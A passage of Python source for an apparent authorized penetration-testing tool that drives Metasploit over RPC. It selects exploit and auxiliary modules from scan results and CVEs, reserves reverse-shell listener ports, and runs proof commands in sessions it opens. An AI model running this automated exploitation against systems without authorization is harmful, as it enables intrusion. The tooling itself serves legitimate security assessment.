#!/usr/bin/env python3
# =============================================================================
# Location    automation/msf.py
# Author      Keith Pachulski
# Company     Red Cell Security LLC
# Email       keith@redcellsecurity.org
# Website     www.redcellsecurity.org
#
# License     MIT License
#
# Purpose     All Metasploit interaction over msfrpcd: candidate assembly across
#             CVE, product, auxiliary, and curated unauthenticated tiers; the fire
#             path; the credential brute; and the auxiliary run path that records
#             proven unauthenticated access.
#             Product-name matches are on whole module-name keys, gated by
#             protocol and by the detected version's CVE list.
#
# SECURITY NOTICE
#             This software is intended for authorized security assessment and
#             defensive operations only. Use it exclusively on systems you own or
#             are explicitly permitted to test. Unauthorized use may violate law.
#
# DISCLAIMER
#             This software is provided "as is" without warranty of any kind. The
#             author and Red Cell Security LLC accept no liability for damage or
#             misuse arising from its operation.
# =============================================================================

"""
msf.py - all Metasploit interaction over msfrpcd.

Owns CVE-to-module search, the Great/Excellent rank filter, the DoS exclusion,
console-driven check, and the fire path (payload selection, LHOST/LPORT, execute,
session attribution by exploit uuid). Concurrency-safe: pymetasploit3 issues one
requests.post per RPC call, checks use an isolated console each, and LPORTs come
from a bounded thread-safe pool. Stopping the handler job after a session lands
frees the listener without killing the session, so LPORTs are safe to reuse.

Connection config comes from the environment (MSF_RPC_HOST, MSF_RPC_PORT,
MSF_RPC_PASS, MSF_RPC_SSL, MSF_RPC_USER) with optional overrides. msfrpcd serves
SSL by default, so ssl defaults to True here even though the library default is
False.
"""

from __future__ import annotations

import logging
import os
import queue
import re
import socket
import subprocess
import sys
import threading
import time
from dataclasses import dataclass

from state import Access, Candidate, Credential, Session

logger = logging.getLogger(__name__)

_ANSI = re.compile(r"\x1b\[[0-9;]*m")

# MSF numeric rank constants and their names.
_RANK_NAMES = {
    0: "manual", 100: "low", 200: "average", 300: "normal",
    400: "good", 500: "great", 600: "excellent",
}
_RANK_VALUES = {v: k for k, v in _RANK_NAMES.items()}

# Public name->value map for callers tuning the rank floor (e.g. --min-rank).
RANK_VALUES = dict(_RANK_VALUES)

# nmap service names that carry no real version and are not worth searching:
# tcpwrapped means the handshake completed but the service closed before any
# banner, unknown/empty means no identification.
_NON_ACTIONABLE_SERVICES = frozenset({"", "tcpwrapped", "unknown"})

# Generic service/product tokens too broad to search Metasploit by name: a bare
# search floods candidates, and the CVE path already covers these. Product-name
# search is skipped when the most specific token is one of these.
_GENERIC_PRODUCT_TOKENS = frozenset({
    "http", "https", "www", "html", "ssl", "tls", "ssh", "smtp", "smtps",
    "imap", "imaps", "pop3", "pop3s", "dns", "domain", "ldap", "ldaps",
    "tcp", "udp", "ftp",
    "ftps", "telnet", "ident", "ntp", "snmp", "rpc", "rpcbind", "msrpc",
    "netbios", "microsoft", "generic", "unknown", "service", "server",
    "daemon", "linux", "unix", "windows", "engine",
})

# Protocol families named by Metasploit module path segments, mapped to the nmap
# service names that speak them. A product-matched module whose path names one of
# these protocols is dropped when the service is identified as a different one, so
# an FTP exploit (exploit/windows/ftp/httpdx_tolog_format) is never fired at an
# HTTP port because both products share a token. Services nmap names outside
# this table, and modules whose path names no protocol, are not constrained.
_PROTOCOL_SERVICES = {
    "ftp": {"ftp", "ftps", "ftp-proxy"},
    "http": {"http", "https", "http-proxy", "http-alt", "https-alt", "http-mgmt",
             "https-mgmt", "ajp13", "webcache", "upnp"},
    "smtp": {"smtp", "smtps", "submission"},
    "imap": {"imap", "imaps"},
    "pop3": {"pop3", "pop3s"},
    "ssh": {"ssh"},
    "telnet": {"telnet"},
    "smb": {"microsoft-ds", "netbios-ssn", "smb"},
    "samba": {"microsoft-ds", "netbios-ssn", "smb"},
    "mysql": {"mysql"},
    "postgres": {"postgresql"},
    "mssql": {"ms-sql-s", "mssql"},
    "irc": {"irc", "ircs-u"},
    "vnc": {"vnc"},
    "rdp": {"ms-wbt-server", "rdp"},
    "snmp": {"snmp"},
    "ldap": {"ldap", "ldaps"},
    "dns": {"domain", "dns"},
}

# Vendor prefixes that name MANY unrelated products, so the bare vendor token
# substring-matches every one of that vendor's module paths (apache ->
# apache_airflow / apache_couchdb / apache_druid / ...). Never used as a standalone
# product-search term when a more specific product token is present; the specific
# product still searches by its own token and by CVE.
_VENDOR_PREFIX_TOKENS = frozenset({
    "apache", "oracle", "cisco", "adobe", "vmware", "redhat", "juniper",
    "fortinet", "citrix", "atlassian", "sap",
})


def _product_search_terms(service):
    """Distinctive lowercase alphanumeric tokens (>=4 chars, non-generic) from the
    service product (preferred) or name, longest first. Returns a list so a
    multi-word product like 'Apache Tomcat' searches every component rather than
    only the longest token. Empty when nothing specific enough is present.

    The name is only trusted when nmap actually probed the service. nmap fills the
    product field only on a real probe, but the name can be a bare port-table guess
    (method 'table'), for example port 3001 labelled 'nessus' with no banner. Using
    a table guess as a search term fires phantom exploits at a service that was
    never confirmed, so an unprobed name is ignored here and left for display only."""
    source = service.product
    if not source and (service.method or "").lower() == "probed":
        source = service.name
    source = source or ""
    toks = [t for t in re.findall(r"[a-z0-9]+", source.lower())
            if len(t) >= 4 and t not in _GENERIC_PRODUCT_TOKENS]
    # A bare vendor prefix matches every unrelated product of that vendor, so use it
    # only when no more specific product token is present ("Apache httpd" searches
    # httpd, not apache; "Apache" alone still searches apache as a last resort).
    specific = [t for t in toks if t not in _VENDOR_PREFIX_TOKENS]
    toks = specific or toks
    out = []
    for t in sorted(toks, key=len, reverse=True):
        if t not in out:
            out.append(t)
    return out


def _product_relevant(term, fullname):
    """True if the module path plausibly matches the product term. Both sides are
    compared with non-alphanumerics stripped, so a concatenated product token
    (unrealircd, from nmap's product field) matches a module path that splits the
    same words (unreal_ircd_3281_backdoor), while the daemon-stripped form still
    matches (distccd -> distcc_exec)."""
    t = re.sub(r"[^a-z0-9]", "", (term or "").lower())
    if not t:
        return False
    keys = _module_name_keys(fullname)
    if t in keys:
        return True
    # Daemon-stripped match (distccd -> distcc) only when the stripped form is itself
    # a distinctive token, never a generic one: "httpd" must not strip to "http" and
    # then match every module under an /http/ path (apache_airflow, apache_couchdb...).
    if t.endswith("d") and len(t) > 4:
        stripped = t[:-1]
        return stripped not in _GENERIC_PRODUCT_TOKENS and stripped in keys
    return False


def _module_name_keys(fullname):
    """The names a product term may match in a module path: every directory
    segment whole (samba, mysql, tomcat), and the module leaf's leading words
    joined (unreal, unrealircd, unrealircd3281, ...), separators dropped. Matching
    is on these whole keys, not substrings, so httpd no longer matches httpdx or
    httpdasm, smtpd no longer matches opensmtpd, and postfix no longer matches the
    second word of gld_postfix."""
    segs = [s for s in (fullname or "").lower().split("/") if s]
    if not segs:
        return set()
    keys = {re.sub(r"[^a-z0-9]", "", s) for s in segs[:-1]}
    words = [w for w in re.split(r"[^a-z0-9]+", segs[-1]) if w]
    for i in range(1, len(words) + 1):
        keys.add("".join(words[:i]))
    keys.discard("")
    return keys


def _protocol_conflict(fullname, service):
    """True when the module path names a protocol the service is identified as not
    speaking. Only applies when the service name is one this table knows."""
    name = (service.name or "").lower()
    if name.startswith("ssl/"):
        name = name[4:]
    if not name or not any(name in v for v in _PROTOCOL_SERVICES.values()):
        return False
    for seg in (fullname or "").lower().split("/")[:-1]:
        allowed = _PROTOCOL_SERVICES.get(seg)
        if allowed is not None and name not in allowed:
            return True
    return False


def _service_name_term(service):
    """A single Metasploit search term from the nmap service NAME, or "" when the
    name is not usable. nmap's service name is often the module family token the
    product string lacks (java-rmi, whose product is "GNU Classpath grmiregistry",
    maps to java_rmi_server). The name is trusted only on a real probe, since a bare
    port-table guess is display-only and never a search key. Generic names are
    dropped, and nmap's separators are folded to underscore so the whole name
    searches as one token (java-rmi -> java_rmi) and a short protocol part like rmi
    is not lost to the product-token length floor."""
    if (service.method or "").lower() != "probed":
        return ""
    raw = (service.name or "").strip().lower()
    base = re.sub(r"[^a-z0-9]", "", raw)
    if len(base) < 4 or base in _GENERIC_PRODUCT_TOKENS:
        return ""
    parts = [p for p in re.split(r"[^a-z0-9]+", raw) if p]
    if parts and all(p in _GENERIC_PRODUCT_TOKENS for p in parts):
        return ""
    return re.sub(r"[-\s]+", "_", raw)


def _name_relevant(term, fullname):
    """Stricter relevance for a SERVICE-NAME search term than _product_relevant. The
    term must match the START of a module path segment (separators stripped), so a
    normalized service name like "java_rmi" still matches exploit/multi/misc/
    java_rmi_server, but a short generic service name like "exec" (rexec on 512) no
    longer matches every *_exec module (escan_password_exec, adb_server_exec,
    cleanup_exec). A bare substring-anywhere match floods on these short names."""
    t = re.sub(r"[^a-z0-9]", "", (term or "").lower())
    if len(t) < 3:
        return False
    for seg in (fullname or "").lower().split("/"):
        if re.sub(r"[^a-z0-9]", "", seg).startswith(t):
            return True
    return False

_MODULE_TYPES = ("exploit", "auxiliary", "post", "payload", "encoder", "nop", "evasion")

_PLATFORMS = (
    "windows", "linux", "unix", "osx", "android", "apple_ios", "solaris",
    "bsd", "aix", "java", "php", "python", "ruby", "nodejs", "multi",
    "firefox", "mainframe", "netware",
)



# OS-family taxonomy for the candidate platform filter. A module's declared
# platform comes from Metasploit metadata (module.info), not from its path, so
# new platform tokens are inherited automatically. The only static data here is
# the real OS family tree: a module is compatible with a host when its platform
# and the host family share a lineage (one is the other or an ancestor of it).
# Language and runtime platforms are OS-agnostic and always allowed. An unknown
# host family disables the filter entirely (fire-all fallback).
_AGNOSTIC_PLATFORMS = frozenset({
    "multi", "java", "php", "python", "ruby", "nodejs", "perl", "firefox",
    "generic",
})

# child -> parent in the OS family tree. Roots (unix, windows, android, ...) have
# no entry. This is stable OS domain knowledge, not the Metasploit platform list.
_OS_FAMILY_PARENT = {
    "linux": "unix",
    "bsd": "unix",
    "freebsd": "bsd",
    "openbsd": "bsd",
    "netbsd": "bsd",
    "bsdi": "bsd",
    "osx": "bsd",
    "solaris": "unix",
    "aix": "unix",
    "hpux": "unix",
    "irix": "unix",
}

# Synonyms folded to the canonical family token. Kept minimal: this is not a
# platform registry, only known aliases MSF or nmap may emit for the same OS.
_PLATFORM_ALIASES = {
    "macos": "osx", "mac_os": "osx", "mac_os_x": "osx", "darwin": "osx",
    "win": "windows", "win32": "windows", "win64": "windows",
    "nix": "unix", "gnu_linux": "linux",
}

# Tokens recognized when metadata is absent and we fall back to the module path.
# Unified on the family tree so the fallback shares one vocabulary with the match.
_KNOWN_PLATFORM_TOKENS = (
    frozenset(_OS_FAMILY_PARENT)
    | frozenset(_OS_FAMILY_PARENT.values())
    | frozenset({"unix", "windows", "android", "apple_ios", "netware",
                 "mainframe", "solaris"})
    | _AGNOSTIC_PLATFORMS
)


def _normalize_platforms(raw):
    """Module.info platform field (list, comma/space string, or None) to a token set."""
    if not raw:
        return frozenset()
    parts = raw if isinstance(raw, (list, tuple, set)) else re.split(r"[,\s/]+", str(raw))
    out = set()
    for p in parts:
        t = re.sub(r"[^a-z0-9_]", "", str(p).lower())
        if t:
            out.add(_PLATFORM_ALIASES.get(t, t))
    return frozenset(out)


def _family_ancestors(tok):
    """The token plus every ancestor up the OS family tree, self first."""
    seen = [tok]
    cur = tok
    while cur in _OS_FAMILY_PARENT:
        cur = _OS_FAMILY_PARENT[cur]
        if cur in seen:
            break
        seen.append(cur)
    return seen


def _family_compatible(module_plat, host_family):
    """True if a module platform token shares an OS lineage with the host family.
    Agnostic platforms and an unknown host family always pass; otherwise one must be
    an ancestor of the other, so a unix module fires on linux and freebsd does not."""
    if module_plat in _AGNOSTIC_PLATFORMS:
        return True
    if not host_family:
        return True
    mp = _PLATFORM_ALIASES.get(module_plat, module_plat)
    hf = _PLATFORM_ALIASES.get(host_family, host_family)
    if mp == hf:
        return True
    return hf in _family_ancestors(mp) or mp in _family_ancestors(hf)


def _platform_from_path(fullname):
    """Last-resort platform token from the module path, used only when metadata
    carries no platform. One-token set when the path segment names a known family or
    agnostic platform, else an empty set (no constraint)."""
    parts = (fullname or "").split("/")
    if len(parts) >= 2:
        tok = _PLATFORM_ALIASES.get(parts[1], parts[1])
        if tok in _KNOWN_PLATFORM_TOKENS:
            return frozenset({tok})
    return frozenset()


# SMB answers on both 139 and 445 on a Windows host. 445 is direct-hosted SMB;
# 139 is the NetBIOS session service, whose session table on Server 2008 R2 and
# earlier does not survive a sustained multi-threaded login scan (observed: both
# 2008 R2 hosts in a lab /24 stopped answering with smb_login on 139 as their
# last operation). A host offering both is bruted on 445 only; 139 is used when
# it is the sole SMB port.
DEFERRED_BRUTE_PORTS = frozenset({139})

# Ports that carry the same service as each other. SMB answers on both 139 and
# 445, so a credential recovered on one is valid on the other, and a deferred
# port is only skipped when the peer that replaces it is actually open. Used to
# keep the deferral confined to the brute phases: the exploit paths still reach a
# credential whichever SMB port recovered it.
BRUTE_PORT_PEERS = {139: frozenset({445}), 445: frozenset({139})}

# MSF session types that prove code execution on the target. A login scanner run
# with CreateSession also opens protocol-client sessions (smb, mysql, mssql,
# postgres, ldap, vnc). Those are a credential result, not a compromise, and they
# cannot answer a proof-of-execution command, so they are reported as the
# credential they are and never recorded as a session on the run.
EXEC_SESSION_TYPES = frozenset({"shell", "meterpreter", "powershell"})

# A seeded login-opener is fired with one already-verified credential against a
# session-capable service, so the protocol-client session it opens (ssh, ftp,
# telnet) IS the deliverable, not an incidental credential echo. The opener path
# alone widens the kept set to these; the global EXEC_SESSION_TYPES is unchanged,
# so exploit-opened protocol-client sessions keep their old credential-only
# semantics.
BRUTE_OPENER_SESSION_TYPES = EXEC_SESSION_TYPES | frozenset({
    "ssh", "ftp", "telnet", "mysql", "postgresql", "mssql", "smb", "vnc",
    "ldap", "winrm"})


# Fire dispositions. session/no_session/error are outcomes of a real attempt;
# these three are decided before or instead of one. DEFERRED means the module
# needs a login the run has not recovered yet, so it is handed to the re-fire
# phase rather than fired with a guess. REJECTED means the module cannot match
# this target at all, so firing it could only ever burn the exploit timeout.
FIRE_BLOCKED = "blocked"
FIRE_DEFERRED = "deferred"
FIRE_REJECTED = "rejected"

# Ports a module defaults RPORT to when it speaks HTTP to its target. Read from
# the module's own default rather than inferred from its option names: options
# like URIPATH, SRVHOST and SRVPORT describe the payload server WE stand up, not
# the target's transport, so a non-HTTP exploit that stages over HTTP declares
# them too (java_rmi_server talks RMI to 1099 and serves the class over its own
# HTTP listener).
_HTTP_DEFAULT_PORTS = frozenset({80, 443, 8000, 8008, 8080, 8443, 8888})

# Services that definitively do not speak HTTP. An allowlist, not the inverse of
# an HTTP list, so an unfamiliar or unidentified service never triggers a
# rejection. Only a module whose own default RPORT is HTTP, aimed at one of
# these, is rejected.
_NON_HTTP_SERVICES = frozenset({
    "ssh", "telnet", "ftp", "ftp-data", "smtp", "submission",
    "netbios-ssn", "netbios-ns", "microsoft-ds", "ldap", "ldapssl",
    "kerberos-sec", "kpasswd5", "domain", "mysql", "ms-sql-s",
    "postgresql", "oracle-tns", "vnc", "ms-wbt-server", "java-rmi",
    "rmiregistry", "rpcbind", "nfs", "mountd", "irc", "ircs", "snmp",
    "imap", "imaps", "pop3", "pop3s", "redis", "mongodb", "memcached",
    "exec", "shell", "login", "sip", "afp", "rsync", "x11", "distccd",
    "ajp13", "iscsi", "nrpe", "svn", "git",
})


class MsfUnavailable(Exception):
    pass


@dataclass
class MsfConfig:
    host: str = "127.0.0.1"
    port: int = 55553
    password: str = ""
    ssl: bool = True
    username: str = "msf"
    aux_timeout: int = 120           # per-module cap for auxiliary/unauth runs
    exploit_timeout: int = 90
    brute_timeout: int = 600        # per-service login scanner cap
    brute_threads: int = 8          # parallel attempts within one login scanner
    cred_user: str = ""             # default USERNAME for credentialed exploits
    cred_pass: str = ""             # default PASSWORD for credentialed exploits
    candidates_per_service: int = 5
    rank_floor: int = 400           # Good and up
    product_search: bool = True     # also search msf by product/service name
    auxiliary_search: bool = True   # include type=auxiliary in candidate search
    lport_base: int = 4444
    lport_count: int = 32
    lhost: str = ""                 # optional pin; empty means derive per target

    @classmethod
    def from_env(cls, **overrides):
        cfg = cls(
            host=os.environ.get("MSF_RPC_HOST", "127.0.0.1"),
            port=int(os.environ.get("MSF_RPC_PORT", "55553")),
            password=os.environ.get("MSF_RPC_PASS", ""),
            ssl=os.environ.get("MSF_RPC_SSL", "1") not in ("0", "false", "False", "no"),
            username=os.environ.get("MSF_RPC_USER", "msf"),
        )
        for k, v in overrides.items():
            if v is not None and hasattr(cfg, k):
                setattr(cfg, k, v)
        return cfg


class MsfClient:
    def __init__(self, cfg: MsfConfig, on_activity=None):
        self.cfg = cfg
        self._on_activity = on_activity
        self._client = None
        self._lport_pool: queue.Queue = queue.Queue()
        for p in range(cfg.lport_base, cfg.lport_base + cfg.lport_count):
            self._lport_pool.put(p)
        # module fullname -> declared platform token set, cached per run
        self._platform_cache = {}
        self._info_cache = {}

    def _activity(self, source, text):
        if not self._on_activity:
            return
        try:
            self._on_activity(source, text)
        except Exception:
            pass

    # -- connection --

    def connect(self):
        if not self.cfg.password:
            raise MsfUnavailable("MSF_RPC_PASS is empty; msfrpcd password required")
        try:
            from pymetasploit3.msfrpc import MsfRpcClient
        except Exception as e:
            raise MsfUnavailable(f"pymetasploit3 not installed: {e}")
        import socket
        import time
        timeout = getattr(self.cfg, "connect_timeout", 90)
        deadline = time.monotonic() + timeout
        # msfrpcd binds its port only after loading the whole framework, which can
        # take tens of seconds after the process spawns. Wait quietly for the port
        # to listen before attempting the RPC connect, so a just-restarted daemon
        # does not fail the run.
        waited = False
        while time.monotonic() < deadline:
            try:
                with socket.create_connection(
                        (self.cfg.host, self.cfg.port), timeout=2):
                    break
            except OSError:
                waited = True
                time.sleep(1.0)
        if waited:
            logger.info("waited for msfrpcd to begin listening on %s:%s",
                        self.cfg.host, self.cfg.port)
        # Port is up (or we ran out of time); attempt the RPC connect, retrying
        # briefly in case the API is not serving yet.
        while True:
            try:
                self._client = MsfRpcClient(
                    self.cfg.password, server=self.cfg.host, port=self.cfg.port,
                    ssl=self.cfg.ssl, username=self.cfg.username)
                ver = self._client.core.version
                logger.info("msfrpcd connected: %s", ver)
                return self
            except Exception as e:
                if time.monotonic() >= deadline:
                    raise MsfUnavailable(
                        f"cannot connect to msfrpcd at "
                        f"{self.cfg.host}:{self.cfg.port} after {timeout}s: {e}")
                time.sleep(2.0)

    def close(self):
        if self._client is not None:
            try:
                self._client.logout()
            except Exception:
                pass

    # -- sessions --

    def session_list(self):
        """Live session table from msfrpcd as {id: meta_dict}. Empty on error."""
        try:
            return dict(self._client.sessions.list or {})
        except Exception as e:
            logger.warning("could not list sessions: %s", e)
            return {}

    def session_handle(self, sid):
        """Resolve a session id to (handle, type_str). (None, '') if not found.
        The handle is the pymetasploit3 session object for read/write. Some session
        types (for example smb) are not interactive read/write consoles and the
        client library raises when constructing a handle for them, so the type is
        read from the session table first and the handle is only built for types
        this console can drive. For those, (None, type_str) is returned so the
        caller can report the type without crashing."""
        sessions = self.session_list()
        key = next((k for k in sessions if str(k) == str(sid)), None)
        if key is None:
            return None, ""
        stype = str(sessions[key].get("type", ""))
        try:
            handle = self._client.sessions.session(key)
        except Exception as e:
            logger.warning("session %s is type '%s' and cannot be attached as an "
                           "interactive console: %s", sid, stype or "unknown", e)
            return None, stype
        return handle, stype

    def session_stop(self, sid):
        """Close a session by id. Returns True if a matching session was found and
        the stop was issued, False if no such session exists. Any RPC error from
        the stop itself propagates to the caller. Session types the client library
        cannot construct a handle for (for example smb) are stopped with a direct
        session.stop RPC call, so any session can be terminated."""
        sessions = self.session_list()
        key = next((k for k in sessions if str(k) == str(sid)), None)
        if key is None:
            return False
        try:
            self._client.sessions.session(key).stop()
        except Exception:
            self._client.call("session.stop", [str(key)])
        return True

    def capture_proof(self, sid, os_family="", timeout=10, cap=4096):
        """Run read-only proof-of-execution commands in a session and return their
        combined output, so the evidence of access is recorded before the session
        is killed. Command set is by session type and, for a plain shell, the host
        os family: meterpreter gets getuid and sysinfo; a Windows shell gets whoami,
        hostname, and ver; any other shell gets id, hostname, and uname -a. Each
        command is capped at `timeout` seconds and the whole proof at `cap` bytes.
        A non-interactive session type (for example smb) yields a note, not output.
        Best effort: a failed command is recorded inline rather than raised."""
        handle, stype = self.session_handle(sid)
        stype = (stype or "").lower()
        if handle is None:
            return (f"session type '{stype or 'unknown'}' is not an interactive "
                    "console; no proof command run") if stype else ""
        if stype == "meterpreter":
            cmds = ["getuid", "sysinfo"]
        elif "win" in (os_family or "").lower():
            cmds = ["whoami", "hostname", "ver"]
        else:
            cmds = ["id", "hostname", "uname -a"]
        parts = []
        for cmd in cmds:
            out = self._proof_cmd(handle, stype, cmd, timeout)
            parts.append(f"$ {cmd}\n{out.strip()}")
            if sum(len(p) for p in parts) >= cap:
                break
        return "\n".join(parts)[:cap]

    def _proof_cmd(self, handle, stype, cmd, timeout):
        """One proof command with a hard time cap, run on a worker thread so a
        session that never returns cannot hang teardown. Returns the output text or
        a bracketed note. Shell output is read in short polls until it goes quiet or
        the cap is reached; meterpreter uses run_with_output."""
        result = {}

        def _work():
            try:
                if stype == "meterpreter":
                    result["out"] = handle.run_with_output(cmd + "\n", ["\n"])
                    return
                handle.write(cmd + "\n")
                buf = []
                quiet = 0
                deadline = time.time() + timeout
                while time.time() < deadline:
                    time.sleep(0.3)
                    chunk = _shell_read(handle)
                    if chunk:
                        buf.append(chunk)
                        quiet = 0
                    else:
                        quiet += 1
                        if buf and quiet >= 2:
                            break
                result["out"] = "".join(buf)
            except Exception as e:
                result["out"] = f"[proof error: {e}]"

        t = threading.Thread(target=_work, name="proof", daemon=True)
        t.start()
        t.join(timeout + 1)
        if t.is_alive():
            return "[proof timed out]"
        return result.get("out", "")

    def db_status(self):
        """Raw msfrpcd database status dict, or None if the call fails."""
        try:
            return self._client.db.status
        except Exception as e:
            logger.debug("db.status failed: %s", e)
            return None

    def db_ready(self, probe_cve="CVE-2017-0144", slow_threshold=3.0):
        """True if the postgres cache is connected. Primary signal is db.status
        reporting a connected db; fallback is a timed search, since an uncached
        search is markedly slower than a cached one."""
        st = self.db_status()
        if isinstance(st, dict) and st.get("db"):
            return True
        start = time.time()
        try:
            self._client.modules.search("cve:" + probe_cve)
        except Exception:
            return False
        return (time.time() - start) < slow_threshold

    # -- search and candidate assembly --

    def _search_cve(self, cve_id):
        try:
            res = self._client.modules.search("cve:" + cve_id)
        except Exception as e:
            logger.warning("module search failed for %s: %s", cve_id, e)
            return []
        return res or []

    def _search_term(self, term):
        """Free-text Metasploit module search by product/service name."""
        try:
            res = self._client.modules.search(term)
        except Exception as e:
            logger.warning("module search failed for '%s': %s", term, e)
            return []
        return res or []

    def _acceptable(self, entry):
        """Fireable or runnable module. Exploits and auxiliary both qualify; dos and
        local are excluded (dos is destructive-only, local needs an existing
        session). The exploit rank floor is applied to exploit modules only, since
        auxiliary modules do not carry the exploit rank system and would be filtered
        out wholesale by it."""
        mtype = entry.get("type")
        if mtype == "auxiliary":
            if not self.cfg.auxiliary_search:
                return False
        elif mtype != "exploit":
            return False
        full = entry.get("fullname", "")
        segs = full.split("/")
        if "dos" in segs:
            return False
        if mtype == "auxiliary" and len(segs) > 1 and segs[1] in ("server", "spoof"):
            # auxiliary/server/* stands up a listener on our side (credential
            # capture, rogue services); it never tests the target.
            return False
        if mtype == "auxiliary" and len(segs) > 1 and segs[1] == "admin":
            # auxiliary/admin/* acts on the target rather than testing it: the
            # Zerologon admin module resets a domain controller's machine account
            # password, the UPnP one rewrites a device's port mappings. Never fired
            # unattended; detection of the same flaws lives in check-only paths.
            return False
        if full in _NEVER_RUN:
            return False
        if "local" in segs:
            # local priv-esc modules need an existing SESSION; they are not remote
            # entry points and only block with "unset required: SESSION" if fired.
            return False
        if "browser" in segs or "fileformat" in segs:
            # client-side exploits stand up a malicious server and wait for a victim
            # to come to us; fired at a listening service they only time out with no
            # session (e.g. exploit/multi/browser/java_rmi_connection_impl burning
            # the attempt before exploit/multi/misc/java_rmi_server).
            return False
        if mtype == "exploit" and _rank_value(entry.get("rank")) < self.cfg.rank_floor:
            return False
        return True

    def _module_platforms(self, fullname):
        """Declared platform token set for a module, from module.info and cached for
        the run. Falls back to the module path only when metadata carries no platform,
        and returns an empty set when neither source constrains it (filter allows)."""
        cached = self._platform_cache.get(fullname)
        if cached is not None:
            return cached
        info = self._module_info(fullname)
        plats = _normalize_platforms(info.get("platform")) if info else frozenset()
        if not plats:
            plats = _platform_from_path(fullname)
        self._platform_cache[fullname] = plats
        return plats

    def _module_info(self, fullname):
        """module.info for a module, cached for the run. {} when unavailable."""
        if fullname in self._info_cache:
            return self._info_cache[fullname]
        info = {}
        mtype, _, ref = (fullname or "").partition("/")
        if mtype and ref:
            try:
                res = self._client.call("module.info", [mtype, ref])
                if isinstance(res, dict):
                    info = res
            except Exception as e:
                logger.debug("module.info failed for %s: %s", fullname, e)
        self._info_cache[fullname] = info
        return info

    def _module_cves(self, fullname):
        """The CVE ids a module declares in its references, uppercased."""
        out = set()
        for ref in self._module_info(fullname).get("references") or []:
            try:
                kind, val = ref[0], ref[1]
            except (TypeError, IndexError, KeyError):
                continue
            if str(kind).upper() == "CVE" and val:
                out.add(f"CVE-{val}".upper() if not str(val).upper().startswith("CVE-")
                        else str(val).upper())
        return out

    def _version_mismatch(self, fullname, service):
        """True when a product-matched module targets CVEs the detected version is
        not affected by. Applies only when nmap identified a version, vulners
        returned that version's CVE list, and the module declares CVEs; otherwise
        nothing is known and the module is kept (backdoors, no-CVE modules, and
        unversioned services still fire). The comparison uses the unfiltered vulners
        list, so a module CVE below the mincvss floor is not mistaken for a miss."""
        if not (service.version or "").strip():
            return False
        known = {c.upper() for c in (getattr(service, "vuln_ids", None) or [])}
        if not known:
            return False
        mod = self._module_cves(fullname)
        return bool(mod) and not (mod & known)

    def _platform_ok(self, fullname, host_os):
        """True if the module may fire at a host of the given OS family. Unknown host
        family allows everything (fire-all fallback); a module with no declared
        platform is allowed; otherwise the module is kept when any declared platform
        shares an OS lineage with the host family, so a freebsd module is dropped on a
        linux host while a unix module is kept."""
        if not host_os:
            return True
        # Path-OS hard constraint: when the module path names a concrete OS family
        # (exploit/solaris/..., /windows/, /bsd/, /aix/, /osx/), that family must
        # itself be host-compatible, regardless of a co-declared generic unix/multi
        # platform in metadata. This drops exploit/solaris/telnet/fuser on a linux
        # host even though the module also lists unix, which the metadata gate below
        # would otherwise accept. Agnostic path segments (multi) and compatible ones
        # (unix, linux) pass through _family_compatible unchanged.
        for pp in _platform_from_path(fullname):
            if not _family_compatible(pp, host_os):
                return False
        plats = self._module_platforms(fullname)
        if not plats:
            return True
        return any(_family_compatible(p, host_os) for p in plats)

    def candidates_for_service(self, service, host_os=""):
        """Search every CVE on the service plus the product name, filter to fireable
        exploit modules, dedup, rank-sort, and cap. Returns a list of Candidate
        (unchecked). host_os is the target's detected OS family (e.g. 'linux');
        when set, modules built for a different OS family are dropped so we do not
        fire a Solaris or Windows exploit at a Linux host. An empty host_os keeps
        every platform, the fire-all fallback for an unfingerprinted target."""
        if (service.name or "").strip().lower() in _NON_ACTIONABLE_SERVICES:
            return []
        label = service.product or service.name or "service"
        self._activity("msf", f"search exploits {label} :{service.port} "
                              f"({len(service.cves)} cve)")
        by_module = {}
        for cve in service.cves:
            hits = self._search_cve(cve.cve_id)
            logger.debug("search %s (%s:%s) -> %d msf module(s)",
                         cve.cve_id, label, service.port, len(hits))
            for entry in hits:
                full = entry.get("fullname", "")
                if not self._acceptable(entry):
                    logger.debug("  reject %s type=%s rank=%s",
                                 full, entry.get("type"), entry.get("rank"))
                    continue
                if not self._platform_ok(full, host_os):
                    logger.debug("  skip %s (platform vs host '%s')", full, host_os)
                    continue
                logger.debug("  accept %s rank=%s", full, entry.get("rank"))
                cur = by_module.get(full)
                if cur is None or cve.cvss > cur[2]:
                    by_module[full] = (entry, cve.cve_id, cve.cvss)
        # Product-name search: catches modules keyed to a service/product rather
        # than a version CVE -- distcc, and the vsftpd/UnrealIRCd/Samba backdoors --
        # which vulners never attaches a CVE to. Every distinctive product token is
        # searched, not just the longest, so multi-word products (Apache Tomcat)
        # are not missed; a hit is kept only if the token that found it appears in
        # the module path (separators ignored, so unrealircd matches unreal_ircd).
        if self.cfg.product_search:
            for term in _product_search_terms(service):
                self._activity("msf", f"search product {term} :{service.port}")
                hits = self._search_term(term)
                logger.debug("search product '%s' (%s:%s) -> %d msf module(s)",
                             term, label, service.port, len(hits))
                for entry in hits:
                    full = entry.get("fullname", "")
                    if full in by_module:
                        continue
                    if not self._acceptable(entry):
                        continue
                    if not _product_relevant(term, full):
                        logger.debug("  skip irrelevant %s", full)
                        continue
                    if _protocol_conflict(full, service):
                        logger.debug("  skip %s (protocol vs service '%s')",
                                     full, service.name)
                        continue
                    if self._version_mismatch(full, service):
                        logger.debug("  skip %s (module CVEs not in %s %s)",
                                     full, service.product, service.version)
                        continue
                    if not self._platform_ok(full, host_os):
                        logger.debug("  skip %s (platform vs host '%s')",
                                     full, host_os)
                        continue
                    logger.debug("  accept %s rank=%s via product '%s'",
                                 full, entry.get("rank"), term)
                    by_module[full] = (entry, "", 0.0)
        # Service-name search: the nmap service name is often the exact Metasploit
        # module family token the product string lacks. nmap reports "java-rmi"
        # where the product is "GNU Classpath grmiregistry", and "search java_rmi"
        # lands exploit/multi/misc/java_rmi_server, which neither the CVE path (no
        # CVE) nor the product tokens (grmiregistry, classpath) reach. Supplemental
        # to the two searches above and deduped against them; the whole name is one
        # term with nmap's separators folded to underscore, so a short protocol part
        # (rmi) is not dropped by the product-token length floor.
        name_term = _service_name_term(service)
        if self.cfg.product_search and name_term:
            self._activity("msf", f"search service {name_term} :{service.port}")
            hits = self._search_term(name_term)
            logger.debug("search service '%s' (%s:%s) -> %d msf module(s)",
                         name_term, label, service.port, len(hits))
            for entry in hits:
                full = entry.get("fullname", "")
                if full in by_module:
                    continue
                if not self._acceptable(entry):
                    continue
                if not _name_relevant(name_term, full):
                    logger.debug("  skip irrelevant %s", full)
